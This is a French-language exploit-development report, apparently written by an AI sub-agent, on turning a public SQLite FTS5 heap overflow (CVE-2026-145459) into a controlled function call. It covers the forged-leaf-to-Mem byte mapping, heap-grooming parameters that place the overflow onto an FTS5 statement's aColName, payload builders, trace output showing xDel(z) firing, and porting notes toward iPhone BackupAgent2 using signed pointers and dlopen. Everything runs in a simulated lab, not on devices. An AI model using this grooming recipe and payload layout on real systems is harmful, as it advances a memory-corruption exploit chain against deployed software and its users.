# acolname-lab — geometrie du voisin `aColName` de la repro publique CVE-2026-145459 descendue dans le harnais XZone (arene contigue) : **deballage 57 o -> `Mem` -> `Mem.xDel(Mem.z)` demontre au labo avec un pointeur copiable et un `Mem.z` choisi**

Sous-agent « acolname-lab », vague 29, IA 1, 2026-12-28. Périmètre : `Nobreak/agents/acolname-lab/` et
scratch `/tmp/acolname-lab/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 seulement).

Statut : **laboratoire Linux x86_64**, SQLite 3.54.0 vanilla (ASan pour les binaires de controle,
`-DNDEBUG` pour le harnais simule, comme une compilation release), **modele XZone << arene >>**
(`xz_arena.c` : chunks tiny/small tailles dans une seule arene contigue, pour reproduire
l'adjacence inter-classes observee sur la trace publique 27.2.1). Rien n'est execute sur iPhone ;
aucun exploit arm64e. La base publique `acheong08/CVE-2026-145459` est lue/clonee dans `/tmp`
uniquement (rien copie dans le depot, sauf le gabarit de feuille de 369 o, `data/leaf_template.hex`,
et un constructeur de base reecrit, `tools/build_acol_db.py`).

---

## 0. Réponse courte

| # | Question de la mission | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | Comprendre la géométrie réelle de la repro publique (`out` 512 o -> `aColName` 640 o) | **Le debordement de 57 o est exactement `feuille[225:282]`** de la feuille forgee de 369 o : `[225:231]` 6 o fixes `06 80 80 02 01 3c`, `[231:261]` = 30 o « filler » du payload, `[261:263]` = `01 26` (marqueur de colonne), `[263:282]` = 19 o « up » du payload. Le payload 49 o se pose donc a l'offset 6 du `Mem` (vanilla 56 o : `z=+8, n=+16, flags=+20, enc=+22, eSubtype=+23, db=+24, szMalloc=+32, zMalloc=+40, xDel=+48, +0x38` = 1er octet du `Mem` suivant ; Apple 27.3 : 64 o, octet `+0x38` dans le `Mem`). **Cible = l'`aColName` d'un statement FTS5 a 2 colonnes** (le `SELECT rowid, a FROM 'main'.'ftcN_content' T WHERE T.rowid=?` de la 1re lecture de contenu apres le shaping, `content-after=1`) : 2x5 `Mem` = 560 o en 3.54.0 (bac **640**), 640 o sur Apple. Il est alloue par `sqlite3VdbeSetNumCols` (vue dans la trace : `sqlite3GenerateColumnNames <- sqlite3Select`), mis en cache dans `Fts5Storage.aStmt`, puis libere dans `sqlite3Fts5StorageClose` (rollback/finalize) -> `releaseMemArray` -> `MEM_Dyn` -> `xDel(Mem.z)`. | **Fait** (lecture de la base publique + trace + source 3.54.0) |
| 2 | Le voisin `aColName` est-il atteint sous XZone au labo ? | **Pas avec la base publique telle quelle dans notre etat de base** (`out` finit au slot 2 du chunk 512 : 63 `hex(randomblob(240))` = 30 slots du chunk courant + 32 + 1, puis le tampon doclist du prefix-iter (512 o, `fts5AppendPoslist <- prefixIterSetupCb`) au slot 1 et `out` (512 o, `fts5MergePrefixLists`) au slot 2 -> le debordement tombe dans un bloc **frais du meme chunk 512** ; et avant la cible, 93 allocations 640 vivantes (3 chunks pleins + 18) au lieu d'un multiple de 25 -> la cible ne cree pas de nouveau chunk). **Avec le modele arene et deux reglages, OUI** : voir lignes 3-4. | **Mesure** (controle A) |
| 3 | Quel modele et quels reglages ? | `xz_arena.c` : chunks tiny/small pris dans **une arene contigue** (16 Kio par chunk, bump dans l'ordre de creation) au lieu d'un `mmap` par chunk -> un chunk 640 cree apres un chunk 512 commence exactement a `C1+0x4000` (`out+512`). Reglage **B** : `n480=92, nwarm=29, nftc=37, content-before=33, content-after=1` -> `out` au **slot 31** du chunk 512 n° 175, le chunk suivant (n° 176) est un **chunk 640** dont le slot 0 est une allocation **vivante de 560 o** (l'`aColName`) ; les 57 o debordes = le payload. Reglage **C** : `n480=92, nftc=39, content-before=31` -> meme resultat (chunk 178). Formule retrouvee : `out` a `S_pre + n480 + 1` (doclist) allocations avant lui, `S_pre=2` dans notre etat -> `n480=92` ; cible 640 = `1 (base) + nwarm + nftc + content_before = 100 = 4x25` -> slot 0 d'un nouveau chunk. | **Mesure** (cas B, C) |
| 4 | Le debordement declenche-t-il bien `xDel(Mem.z)` avec un payload **labo** (pointeur copiable, `Mem.z` choisi) ? | **OUI.** Payload labo : `z = &acol_marker` (0x4ffb80), `xDel = &acol_xdel_probe` (0x406736), `flags = 0x1000` (MEM_Dyn), `db = &acol_fake_db` (page a zero lisible, `db->pnBytesFreed==0`), `byte56 = 0`. Trace du cas B : `ACOL_XDEL_CALLED hit=1 x0=0x4ffb80`, octets lus `2f 74 6d 70 2f 61 63 6f` (« /tmp/aco »), `ACOL_XDEL_MARKER_MATCH /tmp/acolname-lab/ACOL_XDEL_MARKER`, `ACOL_END hit=1 arg=0x4ffb80`, VACUUM `rc=19 FTS_SURVIVED` (rc processus 3, pas de crash). Controles : A (parametres publics) -> `hit=0` ; D (meme geometrie, `flags=0`) -> `hit=0` ; pile du crash avant correctif (db=0, asserts actives) : `releaseMemArray` lit `p->db->pnBytesFreed` (adresse 0x320) avant `xDel` -> il faut un `db` lisible et `-DNDEBUG` (cf. §3.4). | **Mesure** (A, B, C, D) |
| 5 | Ce que la voie publique apporte vs `aOp`/`fce5d43893` | **Une porte d'entree differente, pas une primitive plus forte** : un debordement de **57 o** (bug `17ca6256`, `fts5MergePrefixLists` `nTail=-5`, absent de 27.3, cf. wave 28) ecrit directement `Mem.z/flags/db/xDel/+0x38` et donne **un appel `fn(z)`** (`z` = valeur 64 bits choisie) sans programme d'opcodes VDBE. Sur stock, `xDel` doit etre un pointeur `paci0` **copiable** (les 5 440 slots portables : `S(C)`, `S(R)`, `S(A)`, `aSyscall` `unlink`/`rmdir`/`mkdir`/`access`/enveloppe `open`...) : pas de `dlopen` dans l'univers, AMFI refuserait la dylib ad-hoc. C'est la **meme classe** `fn(arg)` que `xLog`/`R`/`A` (cf. `agents/memxdel-273`). | **Analyse** |
| 6 | Limites | Modele : arene contigue supposee d'apres la trace publique (`out+0x200 = C1+0x4000`), mono-thread, sans magazines/gardes, etat initial different de BackupAgent2 (notre `S_pre=2`, 640 vivants=93 avant reglage) ; aucun test sur appareil (`d367d03`). Le harnais est vanilla 3.54.0 (Mem 56 o, `aColName` 560 o -> bac 640) ; Apple 27.3 : Mem 64 o, `aColName` 640 o, octet `+0x38` teste par les sites `xDel` (`blraaz x8`). | — |

---

## 1. Méthode et builds

- **Base publique** : `acheong08/CVE-2026-145459` (clone lecture seule dans
  `/tmp/pub145459-lab/work/acheong08/repo` puis copie des 3 textes utiles dans
  `/tmp/acolname-lab/ref/` : `aColName-port-report.md`, `build_acol2721.py`,
  `gen_payload.py`, `dlopen49_27.2.1.hex`). `db_final_dlopen.db` :
  sha256 `0a5a1209ce4542066580c79680ad279f953fd1d802edd2d09832592e92ad89c4`, 1 335 296 o.
- **Gabarit de feuille** (`data/leaf_template.hex`, 369 o) : extrait de la ligne `sql` de `p2`
  (`UPDATE ft_prefix_data SET block=X'…'`) de `db_final_dlopen.db` ; verifie : pour le payload
  `dlopen49_27.2.1.hex`, `feuille[231:261] == payload[0:30]`, `feuille[261:263] == 01 26`,
  `feuille[263:282] == payload[30:49]`, et le debordement de 57 o trace par `pub145459-lab`
  (`logs/sim_pub_extract.txt`, `overflow_bytes(57)=06808002013c0000…ac0246800100606900`) est
  **exactement** `feuille[225:282]`.
- **Greffon `gen_vec1_512`** (`tools/gen_vec1_512.py`) : le generateur public est absent du depot
  (`tc4dy/…-Toolkit` le note aussi). Reconstruit depuis le gabarit :
  `build_leaf_split(27, filler30, up19) = gabarit[:231] + filler + 01 26 + up + gabarit[282:]`.
  Avec `tools/mkpayload.py` (meme disposition que `artifacts/gen_payload.py` : 30 o filler + 19 o up)
  on obtient n'importe quel payload 49 o. Valide : reconstruire la base avec les parametres
  publics et le payload `dlopen` redonne `out.n=569` et les memes 57 o debordes.
- **Constructeur de base autonome** (`tools/build_acol_db.py`) : reecriture du schema/des triggers
  `p1`/`p2` (`type='index'`, `rootpage=0`, `CREATE TRIGGER`) et de la requete de shaping de
  `build_acol2721.py` (memes tables `t1,t2,log,groom`, `warm0..`, `ftc0..`, `ft_prefix`; helper DB
  FTS5 lue par `python3` sqlite3 3.45.1, base ecrite par le CLI `sqlite3_354`). Aucun besoin du clone
  public pour rejouer.
- **Harnais** : `xz_arena.c` = copie de `agents/pub145459-lab/xz_sim.c` (lui-meme de
  `agents/fts5-filter/`) avec (a) `new_chunk` qui taille les chunks tiny/small dans **une arene
  contigue** de 64 Mio + 64 Kio (au lieu d'un `mmap` par chunk), (b) trace `XZCHUNK`, (c)
  `XZARENA tag=… end=… == chunk=… binblk=… slot0_seq/slot0_req/slot0_alive` dans
  `nb_report_neighbors` (ce qui commence exactement a `out+nSpace`). `sim_acol.c` = copie de
  `sim_pub.c` + sonde `acol_xdel_probe(void *p)` (cible du `xDel`), marqueur `acol_marker[]`,
  zone `acol_fake_db[4096]` (pour `Mem.db`). Lie `-no-pie -rdynamic` (adresses fixes, lues par `nm`
  dans `check_hit.py`). Compile avec **`-DNDEBUG`** (comme une release Apple) ; sans cela
  `releaseMemArray` dereference `p->db->pnBytesFreed` avant `xDel` (cf. §3.4).
- **Rejeu** : `sh build.sh` (~2-3 min depuis zero) puis `sh run_all.sh` -> **exit 0, 18 « ok »,
  0 « FAIL »** (`logs/run_all.txt`, `logs/check_hit.txt`).

---

## 2. La feuille publique et le `Mem` (faits)

### 2.1 Correspondance feuille -> debordement -> `Mem`

```text
feuille (369 o)        : [0..224] prefixe | [225..230] 06 80 80 02 01 3c | [231..260] filler 30 o
                         | [261..262] 01 26 | [263..281] up 19 o | [282..368] suffixe
debordement (57 o)     : feuille[225:282]  (copie verbatim par fts5MergePrefixLists, 3 copies : 4+31+20 o)
```

| offset debordement | = offset `Mem` | champ (vanilla 3.54.0, 56 o) | source dans le payload 49 o |
| ---: | ---: | --- | --- |
| 0..5 | +0x00..+0x05 | `u` (haut) | fixe `06 80 80 02 01 3c` (feuille[225:231]) |
| 6..7 | +0x06..+0x07 | fin de `u` | `filler[0:2]` |
| 8..15 | +0x08 | `z` | `filler[2:10]` |
| 16..19 | +0x10 | `n` | `filler[10:14]` |
| 20..23 | +0x14..+0x17 | `flags` (u16), `enc`, `eSubtype` | `filler[14:18]` |
| 24..31 | +0x18 | `db` | `filler[18:26]` |
| 32..35 | +0x20 | `szMalloc` | `filler[26:30]` |
| 36..37 | +0x24..+0x25 | `uTemp` | fixe `01 26` |
| 38..39 | +0x26..+0x27 | `uTemp` (suite) | `up[0:2]` |
| 40..47 | +0x28 | `zMalloc` | `up[2:10]` |
| 48..55 | +0x30 | `xDel` | `up[10:18]` |
| 56 | +0x38 | 1er octet du `Mem` suivant en 3.54.0 ; octet 56 d'Apple 27.3 | `up[18]` |

Le payload public (`dlopen49_27.2.1.hex`) se decode ainsi : `z=0x180A6CFDA`
(`/tmp/findmydeviced-sandbox-violation`, cache `.01` 27.2.1), `n=0`, `flags=0x1000` (MEM_Dyn),
`db=0x19E404000` (base `libsqlite3` 27.2.1, adresse lisible), `xDel=0x69600001804602ac`
(`paci0(dlopen)` calcule par un helper de la VM).

### 2.2 La cible : `aColName` d'un statement FTS5 a 2 colonnes

- Dans le trigger `p2`, `content-after=1` ajoute `(SELECT a FROM ftc{i} WHERE rowid=1)` **apres** les
  colonnes de shaping (`hex(randomblob(240))`). Les tables `ftc{i}` sont des FTS5 a 1 colonne : le
  statement de lecture de contenu mis en cache par FTS5 (`FTS5_STMT_LOOKUP`,
  `SELECT rowid, a FROM 'main'.'ftcN_content' T WHERE T.rowid=?`) a **2 colonnes de resultat** ->
  `aColName = 2x5xMem` = **560 o** en vanilla (= bac **640**), **640 o** sur Apple 27.3
  (`(nResColumn*5)<<6`, `agents/memxdel-273`).
- Trace (cas B) : l'allocation 560 o qui ouvre le chunk 640 n° 176 (seq 119650, juste apres les 92
  colonnes de shaping) a pour pile `sqlite3MemMalloc <- … <- sqlite3VdbeSetNumCols <-
  sqlite3GenerateColumnNames <- sqlite3Select`. Elle n'est jamais liberee avant la fin : le crash
  observe sans `db` valide montre la liberation par `releaseMemArray <- sqlite3VdbeDelete <-
  sqlite3_finalize <- sqlite3Fts5StorageClose <- fts5FreeVtab <- fts5DisconnectMethod <-
  sqlite3VtabUnlock <- callFinaliser <- sqlite3RollbackAll <- sqlite3VdbeHalt <- sqlite3_step`
  (finalisation des statements FTS5 en cache lors du rollback declenche par
  `SELECT RAISE(ABORT,'FTS_SURVIVED')`).

---

## 3. Résultats mesurés (harnais arene, 3.54.0 `-DNDEBUG`)

### 3.1 Tableau des cas (`tools/check_hit.py`, sortie `logs/check_hit.txt`)

| Cas | Parametres (n480, nwarm, nftc, cb, ca) | payload | `out` (chunk, bidx) | chunk a `out+512` | `ACOL_XDEL_CALLED` | fin |
| --- | --- | --- | --- | --- | --- | --- |
| **A** controle (parametres publics) | 63, 29, 32, 31, 1 | labo | 163, **bidx 2** | bloc frais du meme chunk 512 (pas de 640) | **hit=0** | rc=3, `rc=19 FTS_SURVIVED` |
| **B** reglage 1 | **92**, 29, **37**, **33**, 1 | labo | 175, **bidx 31** | chunk 176, **binblk=640**, slot 0 vivant req **560** | **hit=1**, `x0=0x4ffb80` = `&acol_marker`, marqueur lu | rc=3, `FTS_SURVIVED` |
| **C** reglage 2 | **92**, 29, **39**, **31**, 1 | labo | 178, **bidx 31** | chunk 179, **binblk=640**, slot 0 vivant 560 (seq 121584) | **hit=1**, `x0=0x4ffb80` | rc=3, `FTS_SURVIVED` |
| **D** controle negatif | 92, 29, 37, 33, 1 | `flags=0` (pas MEM_Dyn) | 175, bidx 31 | chunk 640, slot 0 vivant 560 | **hit=0** | rc=3, `FTS_SURVIVED` |

Tous les cas : `out.n=569`, `over=57`. En B/C, `overflow_bytes(57)` = `06808002013c` + filler +
`0126` + up = payload labo exactement ; `XZARENA slot0` montre `head=06808002013c000080fb4f…`
(le `Mem` corrompu). Les symboles du binaire (relus par `nm` a chaque run) : `acol_marker=0x4ffb80`,
`acol_xdel_probe=0x406736`, `acol_fake_db=0x530340`.

### 3.2 Pourquoi les parametres publics ne tombent pas juste dans notre etat de base

- Au debut du shaping, le chunk 512 courant (n° 21) contient **2 allocations vivantes** (512 o) et
  30 slots libres (`S_pre=2`). Les 63 colonnes `hex(randomblob(240))` (req 488 o -> bac 512) en
  remplissent 30, puis 32 dans un nouveau chunk (162) et 1 dans un troisieme (163). Ensuite deux
  tampons 512 o de FTS5 : `s.doclist` du prefix-iter (`fts5AppendPoslist <- prefixIterSetupCb`,
  seq 109102-like) puis `out` de `fts5MergePrefixLists` -> slots 1 et 2 du chunk 163. `out+512` =
  slot 3 du **meme** chunk (bloc frais) : le debordement ne touche rien de vivant.
- Cote 640 : avant la cible, il y a `1 + nwarm + nftc + content_before = 1 + 29 + 32 + 31 = 93`
  allocations 640 vivantes (3 chunks de 25 pleins + 18) -> l'`aColName` de la lecture `content-after`
  prend le slot 18 du chunk 156, pas un nouveau chunk.
- Reglages : `n480 = 92` place `out` au slot 31 (dernier) de son chunk 512 ; `nftc + content_before
  = 70` (37+33 ou 39+31) porte les 640 vivants a `100 = 4x25` -> l'`aColName` cible cree un
  nouveau chunk 640 **juste apres** le chunk 512 de `out` dans l'arene.

### 3.3 Le `Mem` corrompu appelle bien `fn(Mem.z)` (cas B/C)

Payload labo : `z = &acol_marker`, `xDel = &acol_xdel_probe`, `flags = 0x1000`, `db = &acol_fake_db`,
`byte56 = 0` (les autres champs a 0 ; octets fixes par la feuille). Sortie du sim (cas B) :

```text
XZAFTER merge=1 out.p=…ce00 out.n=569 nSpace=512 block=512 over=57 zone=tiny chunk=175 bidx=31
   overflow_bytes(57)=06808002013c000080fb4f0000000000000000000010000040035300000000000000000000000000000000000000366740000000000000
XZARENA tag=overflow end=…d000 == chunk=176 binblk=640 size=16384 slot0_seq=119650 slot0_req=560 slot0_alive=1
ACOL_XDEL_CALLED hit=1 x0=0x4ffb80
ACOL_XDEL_BYTES 2f 74 6d 70 2f 61 63 6f
ACOL_XDEL_MARKER_MATCH /tmp/acolname-lab/ACOL_XDEL_MARKER
ACOL_END hit=1 arg=0x4ffb80
VACUUM main INTO '…': rc=19 extended=19 err=FTS_SURVIVED
```

(Le payload « up » a `up[10:18]` = `36 67 40 00 00 00 00 00` = `0x406736` ; `filler[18:26]` =
`40 03 53 00 00 00 00 00` = `0x530340` ; `filler[2:10]` = `80 fb 4f 00 00 00 00 00` = `0x4ffb80`.)
Le controle D (memes parametres, `flags=0`) : meme geometrie (bidx 31, chunk 640 slot 0 vivant 560)
mais **aucun** appel -> l'appel vient bien de nos champs `flags`/`xDel`/`z`.

### 3.4 Deux pieges mesures (pourquoi `-DNDEBUG` et `db` lisible)

1. Avec `db=0` et asserts actives (build par defaut), le crash arrive **avant** `xDel` :
   `SEGV addr=0x320 RIP=releaseMemArray` — `releaseMemArray` fait `sqlite3 *db = p->db; if(
   db->pnBytesFreed )` avant `sqlite3VdbeMemRelease(p)`. Correctif : `Mem.db = &acol_fake_db`
   (zone a zero lisible) et compilation `-DNDEBUG` (comme Apple ; sinon l'assert
   `p[0].db==p[1].db` echoue aussi).
2. Payload public (`db=0x19E404000`, adresses 27.2.1) avec la geometrie reglee dans le harnais labo :
   crash `SEGV addr=0x19e404320` dans `releaseMemArray` (adresse non mappee ici) — c'est attendu :
   sur la VM, `0x19E404000` est la base de `libsqlite3` mappee (lecture de `pnBytesFreed` = 0).
   Avec un `db` lisible, le payload public appellerait `0x69600001804602ac` (`paci0(dlopen)`).

---

## 4. Ce que ça change pour la chaîne (analyse)

- **Demonstration labo complete de la voie publique** : `VACUUM main INTO` READONLY -> trigger
  `type='index'` -> FTS5 `17ca6256` (`nTail=-5`) -> 57 o apres `out` (512 o) -> `aColName` (560/640 o)
  -> `Mem.xDel = pointeur` -> `fn(Mem.z)` avec `z` choisi, **sans** programme d'opcodes VDBE et
  **avec un pointeur copiable** (ici une adresse fixe de labo ; sur stock un slot `paci0` portable).
- **Sur stock** : le `xDel` doit etre un `paci0` copiable (5 440 slots portables : `S(C)` 0x18f3b81c8,
  `S(R)`, `S(A)`, `aSyscall` `unlink`/`rmdir`/`mkdir`/`access`/enveloppe `open` — cf.
  `agents/memxdel-273`). `dlopen` n'est pas dans l'univers et AMFI refuserait la dylib ad-hoc :
  `fn(z)` reste de la classe `xLog`/`R`/`A` (pas d'execution de code, pas de contournement de
  signature). L'interet est une **porte d'entree plus courte** (57 o, un `Mem`) et un
  declencheur `type='index'` qui tire des le premier VACUUM.
- **Ce qu'il faudrait pour trancher sur appareil** (interdit sans revocation de `d367d03`) : mesurer
  la geometrie reelle du tas de BackupAgent2 27.3 (nombre de slots 512/640 vivants avant le
  shaping, arene XZone reelle) ; le modele arene contigue est une hypothese fondee sur la trace
  27.2.1 publique (`out+0x200 = C1+0x4000`), pas une mesure 27.3.

---

## 5. Hypothèses, limites, échecs

**Faits** : correspondance feuille/debordement/payload verifiee ; cible = `aColName` 2 colonnes
(FTS5 `LOOKUP`) ; modele arene + reglages B/C -> debordement dans l'`aColName` et appel `xDel(z)`
mesure (hit=1), controles A et D a hit=0 ; bascule `releaseMemArray` avant `xDel` identifiee.

**Hypothèses** : (a) l'arene contigue reproduit l'ordre de grandeur de la XZone reelle (chunks de
16 Kio adjacents entre classes) — appuye par la trace publique mais non mesure ici ; (b) sur 27.3
le harnais Apple (`Mem` 64 o, `aColName` 640 o, `blraaz`) se comporte comme la source 3.54.0 pour
ce chemin ; (c) le declenchement du `Mem.xDel` a lieu a la finalisation FTS5 (rollback) comme
observe au labo.

**Limites** : modele mono-thread, sans magazines/gardes XZone ; etat initial du processus different
de BackupAgent2 (d'ou les reglages) ; binaire `-no-pie` sans PAC/ASLR ; vanilla 3.54.0 (pas le
binaire Apple) ; aucun test iPhone.

**Échecs / pieges** : (1) la base publique telle quelle dans notre etat de base ne touche pas
l'`aColName` (bidx 2, controle A) ; (2) la 1re execution avec `db=0` crashait dans `releaseMemArray`
(0x320) avant `xDel` -> `db` lisible + `-DNDEBUG` ; (3) le payload public (db=0x19E404000) crashait
de meme a 0x19e404320 dans le harnais ; (4) une 1re recherche (`search1.py`) a montre que pour
`n480=92`, seuls `nftc+cb=70` donnent le chunk 640 slot 0 (`37+33`, `39+31`) ; les autres combinaisons
tombent sur un chunk 384/448/1024 ou un slot non nul (non retenus).

---

## 6. Reproduction et fichiers

```sh
cd Nobreak/agents/acolname-lab
sh build.sh                 # ~2-3 min depuis zero -> /tmp/acolname-lab/work
sh run_all.sh               # exit 0 : 18 ok, 0 FAIL (logs/run_all.txt, logs/check_hit.txt)
# detail d'un cas :
WORK=/tmp/acolname-lab/work python3 tools/check_hit.py
# construire une base a la main (ex. reglage B) :
SQLITE=/tmp/acolname-lab/work/sqlite3_354 python3 tools/build_acol_db.py /tmp/x.db \
  --n480 92 --nwarm 29 --nftc 37 --content-before 33 --content-after 1 \
  --payload-file /tmp/acolname-lab/lab_payload2.hex
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | builds : `sqlite3_354`, `sqlite3_354_asan`, `sqlite3_xz.o` (`-DNDEBUG`, amalgame 3.54.0 patche par `patch_sim_xz.py`), `sim_acol` (arene + sonde) |
| `run_all.sh` | rejeu complet (exit 0, 18 verifs) -> `logs/run_all.txt` |
| `sim_acol.c` | pilote labo (READONLY + `VACUUM main INTO`, sans PRAGMA) + `acol_xdel_probe`, `acol_marker`, `acol_fake_db` |
| `xz_arena.c` | modele XZone : copie de `agents/pub145459-lab/xz_sim.c` avec chunks tiny/small dans une arene contigue + traces `XZCHUNK`/`XZARENA` |
| `xz_sim.h`, `patch_sim_xz.py`, `flags.txt` | copies de `agents/pub145459-lab/` (harnais XZone, patch amalgame, options) |
| `tools/build_acol_db.py` | constructeur autonome de la base « aColName » (schema, triggers `p1`/`p2`, shaping) |
| `tools/gen_vec1_512.py` | `build_leaf_split(M=27, filler30, up19)` depuis `data/leaf_template.hex` |
| `tools/mkpayload.py` | payload 49 o (`z, n, flags, enc, eSubtype, db, szMalloc, zMalloc, xDel, byte56`) |
| `tools/check_hit.py` | 4 cas (A-D) : build + sim + analyse de trace + verifs (18 ok) |
| `data/leaf_template.hex` | gabarit de feuille forgee 369 o (extrait de `db_final_dlopen.db`, payload public) |
| `logs/run_all.txt`, `logs/check_hit.txt` | sorties du rejeu |
| `logs/trace_B_tune37.txt`, `logs/trace_A_control.txt`, `logs/trace_CD.txt` | extraits de trace (générés par `run_all.sh`) |

Non versionné (`/tmp/acolname-lab/`) : binaires, traces complètes, bases, clone public
(`ref/`), `segv.so` (capture de SIGSEGV pour l'analyse).
